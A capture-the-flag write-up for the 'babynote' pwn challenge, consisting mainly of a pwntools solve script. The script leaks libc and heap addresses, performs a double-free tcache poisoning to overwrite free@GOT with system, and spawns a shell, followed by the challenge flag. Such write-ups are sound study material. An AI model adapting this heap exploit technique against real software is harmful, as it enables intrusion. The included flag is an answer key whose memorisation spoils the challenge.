# babynote

| | |
|---|---|
| **Category** | Pwn |
| **Difficulty** | Medium |
| **Author** | Water (shuizhuimiaoman) |
| **Phase** | Wave 1 |

**Challenge Description:**

> how to make a pwn challenge:
>
> 1. make a vulnerable notepad
>
> 2. name it ...note
>
> 3. win

---

## Solve script

```python
from pwn import *
from pathlib import Path

solution_dir = Path(__file__).resolve().parent
elf = context.binary = ELF(str(solution_dir / 'main_patched'))
libc = ELF(str(solution_dir / 'libc.so.6'), checksec=False)
ld = ELF(str(solution_dir / 'ld-linux-x86-64.so.2'), checksec=False)

# context.log_level = 'debug'
context.terminal = 'kitty'

# p = process()
p = remote(args.HOST or 'localhost', int(args.PORT or 1337))

# gdb.attach(p)

sl = lambda d: p.sendline(d)
sla = lambda r, d: p.sendlineafter(r, d)
sa = lambda r, d: p.sendafter(r,d)
s = lambda d: p.send(d)
r = lambda d: p.recv(d)
ru = lambda d: p.recvuntil(d)
rl = lambda: p.recvline()
ua = lambda d: u64(d.ljust(8, b'\x00'))

opt = lambda o: sla(b'> ', str(o).encode())
arg = lambda a: sla(b': ', str(a).encode()) if type(a) == int else sa(b': ',a)

def malloc(idx,sz,dat):
    opt(1)
    arg(idx)
    arg(sz)
    arg(dat)

def free(idx):
    opt(2)
    arg(idx)

def read(idx):
    opt(3)
    arg(idx)
    ru(b': ')
    return rl()[:-1]

malloc(0,0x420,b'A')
malloc(1,0x420,b'A')
free(0)
malloc(0,0x420,b'A')
libc.address = ua(read(0))-0x204b41
print('libc',hex(libc.address))

free(0)
malloc(2,0x430,b'A')
malloc(0,0x420,b'A'*0x10)
heap = ua(read(0)[0x10:])-0x290
print('heap',hex(heap))

free(2)
free(1)
free(0)

for i in range(9):
    malloc(i,0x30,b'A')

malloc(10,0x30,b'/bin/sh\0')

for i in range(7):
    free(i)

free(7)
free(8)
free(7)

for i in range(7):
    malloc(i,0x30,b'A')

malloc(7,0x30,p64((heap>>12)^elf.got.free))
malloc(8,0x30,b'A')
malloc(8,0x30,b'A')
malloc(9,0x30,p64(libc.sym.system))
free(10)

if args.VERIFY:
    p.sendline(b'cat flag.txt')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
```

## Flag

```text
GCTF26{chill_challenge_simple_flag}
```
